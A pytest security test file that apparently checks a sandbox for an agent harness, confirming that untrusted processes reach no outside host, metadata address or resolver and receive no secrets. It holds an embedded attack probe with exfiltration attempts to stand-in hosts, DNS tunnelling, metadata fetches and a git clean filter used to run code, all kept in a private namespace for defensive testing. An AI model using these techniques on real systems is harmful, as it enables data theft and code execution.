# tests/security/test_check_network.py
# Purpose: Checks, at the real boundary, that every process Haskap starts on
#   code it does not trust gets the network of its kind and no more.
# Used by: pytest (scripts/run_tests.py collects it).
#
# The invariant, for each kind in untrusted.NETWORK (the target's tests and
# Haskap's re-runs, installs, making the run's environment, probes,
# documentation examples, attachments), for confined git (a filter the
# repository names), and for the browser checks' sandbox: whatever it tries,
# - nothing on the "internet", a private, link-local or cloud metadata address,
#   a fake paid model API or search host, a service on this computer it did not
#   start (a planted one, Haskap's own model proxy), or a resolver (DNS
#   tunnelling) is reached, whether by a socket, through Haskap's registry
#   proxy, or with curl, wget, git or Node;
# - no provider key or session secret is in its environment;
# - what its kind authorizes still works: its own listener on loopback; for the
#   registry-only kinds a real `uv pip install` from a configured registry
#   through the proxy, and a configured index on loopback; for the browser, the
#   application on its own loopback;
# - the run's web search setting neither narrows nor widens it.
# The stand-ins live in a network namespace of the test's own (a user namespace
# maps the test's account; a second one drops every capability before anything
# runs), with documentation and private addresses on its loopback interface,
# and an empty /run/systemd/resolve with a recording stand-in socket in it (made in
# the namespace where the computer has none, as in the desktop app's container):
# nothing leaves the computer, and no real local service or resolver is ever
# connected to.

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

from harness.runtime import confine, sandbox, untrusted

ROOT = Path(__file__).resolve().parents[2]
CAN, WHY = sandbox.available()
pytestmark = pytest.mark.skipif(not CAN or confine.abi() < 6,
                                reason=f"no sandbox here: {WHY or 'Landlock ABI below 6'}")

# The stand-ins' addresses, inside the namespace only.
WEB, PAID, SEARCH, PRIVATE, LINK, METADATA, REGISTRY = (
    "203.0.113.10", "198.51.100.20", "192.0.2.30", "10.20.30.40", "169.254.10.10",
    "169.254.169.254", "203.0.113.50")
ADDRESSES = (WEB, PAID, SEARCH, PRIVATE, LINK, METADATA, REGISTRY)
SECRETS = {"ANTHROPIC_API_KEY": "sk-ant-standin-SECRET-1", "OPENAI_API_KEY": "sk-standin-SECRET-2",
           "ZAI_API_KEY": "zai-standin-SECRET-3", "HASKAP_PROXY_TOKEN": "standin-SECRET-4",
           "GITHUB_TOKEN": "ghp_standin-SECRET-5"}

# Every bypass a check could try, from inside it (standard library, plus the
# tools named in its arguments). One JSON line: each attempt's outcome.
ATTACK = r"""
import json, os, socket, subprocess, sys, threading, urllib.request
raw = sys.argv[1]
a = json.loads(open(raw[1:]).read() if raw.startswith("@") else raw)
out = {}
def tcp(name, host, port, fam=socket.AF_INET):
    try:
        s = socket.socket(fam, socket.SOCK_STREAM); s.settimeout(4)
        s.connect((host, port)); s.sendall(b"GET / HTTP/1.0\r\n\r\n")
        out[name] = "reached " + s.recv(64).decode(errors="replace")[:40]
    except OSError as e:
        out[name] = "refused %s" % (e.errno,)
for name, (host, port) in a["tcp"].items():
    tcp(name, host, port)
tcp("mapped_web", "::ffff:" + a["web"], 80, socket.AF_INET6)
for name, (host, port) in a["udp"].items():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.sendto(b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x05exfil\x00\x00\x01\x00\x01",
                 (host, port))
        out[name] = "sent"
    except OSError as e:
        out[name] = "refused %s" % (e.errno,)
try:
    socket.getaddrinfo("exfil-secret.tunnel.haskap.test", 443)
    out["dns_lookup"] = "resolved"
except OSError as e:
    out["dns_lookup"] = "failed"
for name, path in a["unix"].items():
    try:
        s = socket.socket(socket.AF_UNIX); s.settimeout(4); s.connect(path)
        out[name] = "reached"
    except OSError as e:
        out[name] = "refused %s" % (e.errno,)
proxy = os.environ.get("HTTPS_PROXY", "")
out["proxy_env"] = proxy
if proxy:
    host, port = proxy.rsplit("/", 1)[-1].rsplit(":", 1)
    for name, target in a["connect"].items():
        try:
            s = socket.create_connection((host, int(port)), timeout=4)
            s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (target, target)).encode())
            out[name] = "proxy " + s.recv(64).split(b" ")[1].decode()
        except OSError as e:
            out[name] = "refused %s" % (e.errno,)
for name, url in a["urls"].items():
    try:
        out[name] = "fetched %s" % urllib.request.urlopen(url, timeout=5).status
    except Exception as e:
        out[name] = "failed"
def run(name, argv):
    if not argv[0]:
        return
    try:
        p = subprocess.run(argv, capture_output=True, text=True, timeout=30)
        out[name] = "exit %s" % p.returncode
    except Exception as e:
        out[name] = "failed " + type(e).__name__
for name, argv in a["tools"].items():
    run(name, argv)
try:
    own = socket.socket(); own.bind(("0.0.0.0", 0)); own.listen(1)
    threading.Thread(target=lambda: own.accept()[0].sendall(b"own"), daemon=True).start()
    out["own_listener"] = socket.create_connection(("127.0.0.1", own.getsockname()[1]),
                                                   timeout=4).recv(8).decode()
except OSError as e:
    out["own_listener"] = "refused %s" % (e.errno,)
out["env"] = sorted(os.environ)
out["env_values"] = sorted(set(os.environ.values()))
print("ATTACK " + json.dumps(out), flush=True)
"""

# In the namespace, as the orchestrator: the stand-ins, Haskap's registry
# proxy (configured with the stand-in registry), then every kind of process.
DRIVER = r"""
import contextlib, http.server, json, os, socket, socketserver, subprocess, sys, threading
from pathlib import Path
args = json.loads(sys.argv[1])
sys.path.insert(0, args["root"])
# This process makes no name lookup of its own: only the registry's name resolves
# (the proxy's own lookup), and nothing is looked up in reverse. Before any stand-in
# starts, since HTTPServer names itself with socket.getfqdn: a reverse lookup of the
# stand-in registry's address would go to the system resolver, which is the stand-in
# on 127.0.0.53 where /etc/resolv.conf names it, and be counted as a check's datagram.
real = socket.getaddrinfo
def lookup(host, port, *a, **k):
    if host == "registry.haskap.test":
        return real(args["registry"], port, *a, **k)
    raise socket.gaierror(socket.EAI_NONAME, "not a stand-in")
def no_reverse(address):
    raise socket.herror(1, "not a stand-in")
socket.getaddrinfo = lookup
socket.gethostbyaddr = no_reverse
socket.getfqdn = lambda name="": name
hits = {}
def serve(name, host, port, answer=b"HTTP/1.0 200 OK\r\n\r\nSTANDIN-" ):
    s = socket.socket(socket.AF_INET); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((host, port)); s.listen(16); hits[name] = 0
    def loop():
        while True:
            try:
                c, _ = s.accept()
            except OSError:
                return
            hits[name] += 1
            with contextlib.suppress(OSError):
                c.sendall(answer + name.encode()); c.close()
    threading.Thread(target=loop, daemon=True).start()
for name, (host, port) in args["servers"].items():
    serve(name, host, port)
# The resolver stand-ins: datagrams and streams on 127.0.0.53:53, and the
# local resolver's socket path (an empty folder mounted over the real one).
# Neither waits for an answer, so each is counted when its thread takes it, which
# can be after the sender has exited: settle() sends a marker of this process's own
# behind whatever is queued and waits until both threads reach it.
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.bind(("127.0.0.53", 53)); hits["dns_udp"] = 0
mark = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); mark.bind(("127.0.0.1", 0))
udp_marked, res_marked = threading.Semaphore(0), threading.Semaphore(0)
def udp():
    while True:
        data, sender = u.recvfrom(512)
        if sender == mark.getsockname() and data == b"SETTLE":
            udp_marked.release()
        else:
            hits["dns_udp"] += 1
threading.Thread(target=udp, daemon=True).start()
serve("dns_tcp", "127.0.0.53", 53)
r = socket.socket(socket.AF_UNIX); r.bind(args["resolver"]); r.listen(4); hits["resolver"] = 0
def res():
    while True:
        c, _ = r.accept()
        pid = int.from_bytes(c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)[:4],
                             sys.byteorder)
        c.close()
        if pid == os.getpid():
            res_marked.release()
        else:
            hits["resolver"] += 1
threading.Thread(target=res, daemon=True).start()
def settle():
    mark.sendto(b"SETTLE", ("127.0.0.53", 53))
    with socket.socket(socket.AF_UNIX) as c:
        c.connect(args["resolver"])
        assert udp_marked.acquire(timeout=60) and res_marked.acquire(timeout=60), "not settled"
planted = socket.socket(socket.AF_UNIX); planted.bind(args["planted_unix"]); planted.listen(4)
# The stand-in registry (a PEP 503 index) on a documentation address, and a
# configured index on loopback.
from tests.support.pypi_standin import Index
idx = Index(Path(args["index"]), ["haskapnetpkg"]); idx._build()
seen = []
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **k):
        super().__init__(*a, directory=args["index"], **k)
    def do_GET(self):
        seen.append(self.path); return super().do_GET()
    def log_message(self, *a):
        pass
for host, port in ((args["registry"], 8080), ("127.0.0.1", 8081)):
    srv = http.server.ThreadingHTTPServer((host, port), H); srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
# Haskap's own model proxy, holding a stand-in key, as a run starts it.
from harness.runtime.proxy import Proxy
mp = Proxy({"ANTHROPIC_API_KEY": "sk-ant-standin-SECRET-1"}).start()
model_port = int(mp.base_url.rsplit(":", 1)[1].split("/")[0])
os.environ.update(args["secrets"])
from harness.runtime import confine, host_git, terminal_net, untrusted
from harness.specialists import browser
attack = dict(args["attack"])
attack["tcp"] = {**attack["tcp"], "model_proxy": ["127.0.0.1", model_port]}
report = {}
def run_kind(kind, label=None):
    p = untrusted.run([sys.executable, "-I", "-c", args["probe"], json.dumps(attack)], kind=kind,
                      cwd=Path(args["work"]), timeout=300)
    report[label or kind] = parse(p)
def parse(p):
    line = [x for x in p.stdout.splitlines() if x.startswith("ATTACK ")]
    return {"rc": p.returncode, "said": p.stderr[-6000:],
            **(json.loads(line[-1][7:]) if line else {"missing": p.stdout[-2000:]})}
for kind in untrusted.NETWORK:
    run_kind(kind)
# Controls: the same attempts unconfined (every stand-in answers), and from
# an agent's open terminal (search allowed: the network, but no metadata and
# nothing on this computer it did not start).
settle()
h0 = dict(hits)
c = subprocess.run([sys.executable, "-I", "-c", args["probe"], json.dumps(attack)],
                   capture_output=True, text=True, timeout=300, cwd=args["work"],
                   env={"PATH": os.environ["PATH"]})
report["unconfined"] = parse(c)
o = subprocess.run(confine.command([sys.executable, "-I", "-c", args["probe"], json.dumps(attack)],
                                   [args["work"]], net=confine.OPEN),
                   capture_output=True, text=True, timeout=300, cwd=args["work"],
                   env={"PATH": os.environ["PATH"]})
report["open-terminal"] = parse(o)
settle()
controls = {k: v - h0.get(k, 0) for k, v in hits.items()}
# The run's search setting changes nothing: the most and least restricted
# agent terminals around a check.
for mode in (terminal_net.NONE, terminal_net.OPEN):
    tok = terminal_net.MODE.set(mode)
    try:
        run_kind(untrusted.TESTS, f"tests-under-{mode}")
        ins = untrusted.run([args["uv"], "pip", "install", "--no-deps", "--target",
                             str(Path(args["work"]) / f"t-{mode}"), "--python", sys.executable,
                             "--no-cache", "--index-url",
                             "http://registry.haskap.test:8080/simple", "haskapnetpkg"],
                            kind=untrusted.INSTALLS, cwd=Path(args["work"]), timeout=300)
        report[f"install-under-{mode}"] = {"rc": ins.returncode, "err": ins.stderr[-2000:]}
    finally:
        terminal_net.MODE.reset(tok)
local = untrusted.run([sys.executable, "-I", "-c",
                       "import urllib.request; print(urllib.request.urlopen("
                       "'http://127.0.0.1:8081/simple/', timeout=5).status)"],
                      kind=untrusted.INSTALLS, cwd=Path(args["work"]), timeout=120)
report["local_index"] = local.stdout.strip() or local.stderr[-500:]
# git in a repository an agent wrote: its clean filter runs the attack.
repo = Path(args["work"]) / "repo"
subprocess.run(["git", "init", "-q", str(repo)], check=True)
(repo / ".gitattributes").write_text("*.txt filter=x\n")
(repo / "a.txt").write_text("a\n")
(repo / ".git" / "probe.py").write_text(args["probe"])
(repo / ".git" / "attack.json").write_text(json.dumps(attack))
with open(repo / ".git" / "config", "a") as f:
    f.write(f"[filter \"x\"]\n\tclean = {sys.executable} -I {repo}/.git/probe.py "
            f"@{repo}/.git/attack.json > {repo}/.git/attack.out; cat\n")
g = host_git.run_confined(repo, "add", "a.txt", writable=(repo,))
gout = (repo / ".git" / "attack.out").read_text() if (repo / ".git" / "attack.out").exists() else ""
line = [x for x in gout.splitlines() if x.startswith("ATTACK ")]
report["git"] = {"rc": g.returncode, "said": g.stderr[-2000:],
                 **(json.loads(line[-1][7:]) if line else {"missing": gout[-500:] + g.stderr[-500:]})}
# The browser checks' sandbox (its own network namespace), as a session's.
copy = Path(args["work"]) / "app"; copy.mkdir()
arts = Path(args["work"]) / "artifacts"; arts.mkdir()
argv = browser.worker_argv([sys.executable, "-I", "-c", args["probe"], json.dumps(attack)],
                           browser.worker_binds(copy, arts), copy)
from harness.runtime.run_env import subprocess_env
b = subprocess.run(argv, capture_output=True, text=True, timeout=300,
                   env=subprocess_env(base={"PATH": os.environ["PATH"], "HOME": str(copy),
                                            "LANG": "C.UTF-8"}))
line = [x for x in b.stdout.splitlines() if x.startswith("ATTACK ")]
report["browser"] = {"rc": b.returncode, "said": b.stderr[-2000:],
                     **(json.loads(line[-1][7:]) if line else {"missing": b.stderr[-1500:]})}
settle()
report["hits"] = {k: v - controls.get(k, 0) for k, v in hits.items()}
report["control_hits"] = controls
report["registry_seen"] = seen
report["proxy_requests"] = terminal_net.proxy().requests
report["permissions"] = untrusted.permissions()
mp.stop()
print("REPORT " + json.dumps(report), flush=True)
"""

SETUP = r"""
set -e
ip link set lo up
echo 0 > /proc/sys/net/ipv4/ip_unprivileged_port_start
for a in {addresses}; do ip addr add "$a/32" dev lo; done
if [ ! -d /run/systemd/resolve ]; then
  # No systemd-resolved here (a container such as the desktop app's backend):
  # make the folder in this mount namespace only. Its deepest existing parent
  # gets a tmpfs whose entries are the originals bound back in place, so
  # nothing else under it changes for the checks.
  a=/run/systemd/resolve
  while [ ! -e "$a" ]; do a="${{a%/*}}"; done
  mount --rbind "$a" {orig}
  mount -t tmpfs -o mode=0755 haskap-standin "$a"
  for e in {orig}/* {orig}/.[!.]* {orig}/..?*; do
    [ -e "$e" ] || [ -L "$e" ] || continue
    n="$a/${{e##*/}}"
    if [ -L "$e" ]; then ln -s "$(readlink "$e")" "$n"
    elif [ -d "$e" ]; then mkdir "$n"; mount --rbind "$e" "$n"
    else touch "$n"; mount --bind "$e" "$n"; fi
  done
  mkdir -p /run/systemd/resolve
fi
mount --bind {resolve} /run/systemd/resolve
exec unshare --user --map-user={uid} --map-group={gid} "$@"
"""


# Returns the path of command `name`, or "" when it is not installed.
def _tool(name: str) -> str:
    return shutil.which(name) or ""


# Runs DRIVER once for the module inside the stand-ins' network namespace
# (SETUP), which starts the stand-ins, the registry proxy and the model proxy
# and runs the ATTACK probe as every kind of process; returns its report.
# Skips without unshare, ip, the pinned uv or user namespaces.
@pytest.fixture(scope="module")
def reached(tmp_path_factory):
    if not (shutil.which("unshare") and shutil.which("ip")):
        pytest.skip("this computer has no unshare or ip to make the stand-ins' network")
    from harness.runtime import toolchains

    uv = toolchains.uv()
    if uv is None:
        pytest.skip("no pinned uv here")
    base = tmp_path_factory.mktemp("checknet")
    work, resolve, index, orig = base / "work", base / "resolve", base / "index", base / "orig"
    for d in (work, resolve, index, orig):
        d.mkdir()
    node = toolchains.node()
    nodebin = str(node["bin"]) if node else ""
    web = f"http://{WEB}/"
    attack = {
        "web": WEB,
        "tcp": {"web_80": [WEB, 80], "web_443": [WEB, 443], "paid_api": [PAID, 443],
                "search": [SEARCH, 443], "private": [PRIVATE, 80], "link_local": [LINK, 80],
                "metadata": [METADATA, 80], "registry_direct": [REGISTRY, 8080],
                "local_service": ["127.0.0.1", 9235], "dns_tcp": ["127.0.0.53", 53]},
        "udp": {"udp_dns": ["127.0.0.53", 53], "udp_web": [WEB, 53]},
        "unix": {"resolver": "/run/systemd/resolve/io.systemd.Resolve",
                 "planted_unix": str(base / "planted.sock")},
        "connect": {"via_proxy_web": f"{WEB}:443", "via_proxy_paid": "api.anthropic.com:443",
                    "via_proxy_openai": "api.openai.com:443",
                    "via_proxy_search": "search.haskap.test:443",
                    "via_proxy_tunnel": "exfil-secret.tunnel.haskap.test:443"},
        "urls": {"urllib_web": web, "urllib_paid": "https://api.anthropic.com/v1/messages",
                 "urllib_metadata": f"http://{METADATA}/latest/meta-data/"},
        "tools": {"curl": [_tool("curl"), "-fsS", "-m", "5", "-o", "/dev/null", web],
                  "curl_noproxy": [_tool("curl"), "-fsS", "-m", "5", "--noproxy", "*",
                                   "-o", "/dev/null", web],
                  "curl_search": [_tool("curl"), "-fsS", "-m", "5", "-o", "/dev/null",
                                  "https://search.haskap.test/?q=answer"],
                  "wget": [_tool("wget"), "-q", "-T", "5", "-t", "1", "-O", "/dev/null", web],
                  "git_clone": [_tool("git"), "clone", "-q", f"http://{WEB}/r.git",
                                str(base / "cloned")],
                  "node_fetch": [nodebin, "-e", (f"fetch('{web}').then(r => process.exit(0),"
                                                 " e => process.exit(3))")]},
    }
    servers = {"web_80": [WEB, 80], "web_443": [WEB, 443], "paid_api": [PAID, 443],
               "search": [SEARCH, 443], "private": [PRIVATE, 80], "link_local": [LINK, 80],
               "metadata": [METADATA, 80], "local_service": ["127.0.0.1", 9235]}
    args = {"root": str(ROOT), "probe": ATTACK, "attack": attack, "servers": servers,
            "resolver": str(resolve / "io.systemd.Resolve"),
            "planted_unix": str(base / "planted.sock"), "index": str(index),
            "registry": REGISTRY, "work": str(work), "uv": str(uv), "secrets": SECRETS}
    setup = SETUP.format(addresses=" ".join(ADDRESSES), resolve=resolve, orig=orig,
                         uid=os.getuid(),
                         gid=os.getgid())
    env = {**os.environ, "HASKAP_PYTHON_INDEX": "http://registry.haskap.test:8080/simple",
           "HASKAP_PYTHON_EXTRA_INDEX": "http://127.0.0.1:8081/simple",
           "HASKAP_PRIVATE_INDEXES": "registry.haskap.test"}
    got = subprocess.run(["unshare", "--user", "--map-root-user", "--net", "--mount", "sh", "-c",
                          setup, "sh", sys.executable, "-c", DRIVER, json.dumps(args)],
                         capture_output=True, text=True, timeout=900, env=env, cwd=str(ROOT),
                         check=False)
    if got.returncode != 0 and "unshare" in got.stderr and "REPORT" not in got.stdout:
        pytest.skip(f"no user and network namespace here: {got.stderr[-300:]}")
    line = [x for x in got.stdout.splitlines() if x.startswith("REPORT ")]
    assert line, (got.returncode, got.stdout[-3000:], got.stderr[-3000:])
    return json.loads(line[-1][7:])


KINDS = [*untrusted.NETWORK, "tests-under-none", "tests-under-open", "git", "browser"]
# Reached by no kind, by any route.
OUTSIDE = ("web_80", "web_443", "paid_api", "search", "private", "link_local", "metadata",
           "registry_direct", "local_service", "dns_tcp", "model_proxy", "mapped_web")


# Boundary: each kind's network. No address outside what the kind was given is
# reached by TCP (including an IPv4-mapped address), no datagram socket opens
# (except in the browser's own namespace), no name resolves, no resolver or
# planted socket connects, urllib, curl, wget, git and Node all fail, the
# registry proxy answers 403 to every other target, and no secret is in the
# environment.
@pytest.mark.parametrize("kind", KINDS)
def test_no_kind_of_check_reaches_anything_it_was_not_given(reached, kind):
    r = reached[kind]
    assert "missing" not in r, r
    for name in OUTSIDE:
        assert not r[name].startswith("reached"), (kind, name, r[name])
    if kind != "browser":
        # No datagram socket at all. (The browser's sandbox has a network
        # namespace of its own: what it sends stays on its own loopback, and
        # no stand-in here receives anything: the next test.)
        assert r["udp_dns"].startswith("refused") and r["udp_web"].startswith("refused"), r
    assert r["dns_lookup"] == "failed"
    assert r["resolver"].startswith("refused") and r["planted_unix"].startswith("refused"), r
    for name in ("urllib_web", "urllib_paid", "urllib_metadata"):
        assert r[name] == "failed", (kind, name, r[name])
    for name in ("curl", "curl_noproxy", "curl_search", "wget", "git_clone", "node_fetch"):
        if name in r:
            assert r[name] != "exit 0", (kind, name, r[name])
    # Through Haskap's registry proxy, where it has one: no literal, no model
    # or search provider, no name of the check's choosing (none is even
    # looked up: the tunnel's name never reaches a resolver).
    # Refusal or an upstream error is safe: these non-global stand-ins are
    # not public downloads, and no request may succeed.
    for name in ("via_proxy_web", "via_proxy_paid", "via_proxy_openai", "via_proxy_search",
                 "via_proxy_tunnel"):
        if name in r:
            assert r[name] in {"proxy 403", "proxy 502"}, (kind, name, r[name])
    # No provider key or session secret came with it.
    assert not set(SECRETS) & set(r["env"]), r["env"]
    assert not any("SECRET" in v for v in r["env_values"])


# Controls: unconfined, every stand-in is reached (so a refusal above is the
# confinement's); an agent's open terminal reaches the "internet" but not the
# metadata address, a local service or the model proxy.
def test_the_stand_ins_answer_where_nothing_confines(reached):
    free, opened = reached["unconfined"], reached["open-terminal"]
    for name in ("web_80", "web_443", "paid_api", "search", "private", "link_local",
                 "metadata", "local_service", "model_proxy"):
        assert free[name].startswith("reached"), (name, free[name])
    assert free["udp_dns"] == "sent" and reached["control_hits"]["dns_udp"] >= 1
    for name in ("web_80", "paid_api", "private", "link_local"):
        assert opened[name].startswith("reached"), (name, opened[name])
    for name in ("metadata", "local_service", "model_proxy"):
        assert opened[name] == "refused 13", (name, opened[name])
    assert "refused (it is a cloud metadata address)" in opened["said"]


# No stand-in except the registry served anything to a check, and the
# registry proxy forwarded only to the configured registry.
def test_nothing_was_served_to_any_check_but_its_registry(reached):
    hits = reached["hits"]
    for name in ("web_80", "web_443", "paid_api", "search", "private", "link_local",
                 "metadata", "local_service", "dns_tcp", "dns_udp", "resolver"):
        assert hits[name] == 0, (name, hits)
    asked = [r["target"] for r in reached["proxy_requests"] if r.get("forwarded")]
    assert asked and all("registry.haskap.test:8080" in t for t in asked), asked


# Each kind gets the network it is named for: registry-only kinds have the
# proxy in their environment and reach their own listener, the browser reaches
# its own app, the others reach neither; refused connections are explained on
# the check's own output.
@pytest.mark.parametrize("kind", KINDS)
def test_each_kind_gets_the_network_it_is_given_and_says_so(reached, kind):
    r = reached[kind]
    registries = kind in ("tests", "installs", "tests-under-none", "tests-under-open")
    if kind in untrusted.NETWORK:
        assert (untrusted.NETWORK[kind] == confine.REGISTRIES) == registries
    # Registry-only: the proxy, named to its clients; none: no proxy at all.
    assert bool(r["proxy_env"]) == registries, (kind, r["proxy_env"])
    # What it starts itself it reaches (a test's server; the browser's app).
    expected = "own" if registries or kind == "browser" else "refused 13"
    assert r["own_listener"] == expected, (kind, r["own_listener"])
    if registries:
        # A refused connection is said on the check's own output, with why.
        assert "haskap: connection to 10.20.30.40:80 refused (a private or local network " \
               "address)" in r["said"], r["said"]
        assert "refused (it is a cloud metadata address)" in r["said"]
        assert "a service on this computer this process did not start" in r["said"]


# Registry-only installation works, while Open refuses the non-global stand-in
# rather than treating it as a public download; the loopback index still answers.
@pytest.mark.parametrize("mode", ["none", "open"])
def test_an_authorized_install_works_whatever_the_agents_search(reached, mode):
    got = reached[f"install-under-{mode}"]
    if mode == "open":
        assert got["rc"] != 0, got["err"]
    else:
        assert got["rc"] == 0, got["err"]
    assert any(p.startswith("/files/haskapnetpkg") for p in reached["registry_seen"])
    assert reached["local_index"] == "200", reached["local_index"]


# The run's record names each kind's network as untrusted.NETWORK says, with
# git, the editor and the archive reader on none.
def test_the_record_names_each_kinds_network(reached):
    assert reached["permissions"] == untrusted.permissions()
    p = untrusted.permissions()
    assert {k: p[k] for k in untrusted.NETWORK} == untrusted.NETWORK
    assert p["git"] == p["editor"] == p["archive"] == confine.NONE
    from harness.record.events import RunStart

    assert RunStart.model_fields["network"].default == {}


# Boundary: unnamed kinds. A kind that names no network is refused with
# ValueError before anything runs, and registry-only confinement without a
# proxy is refused too.
def test_an_unnamed_kind_is_refused_before_anything_runs(tmp_path):
    marker = tmp_path / "ran"
    with pytest.raises(ValueError, match="names no network"):
        untrusted.run(["/bin/sh", "-c", f"touch {marker}"], kind="research", cwd=tmp_path)
    with pytest.raises(ValueError, match="registry-only needs the proxy"):
        confine.command(["/bin/true"], [tmp_path], net=confine.REGISTRIES)
    assert not marker.exists()
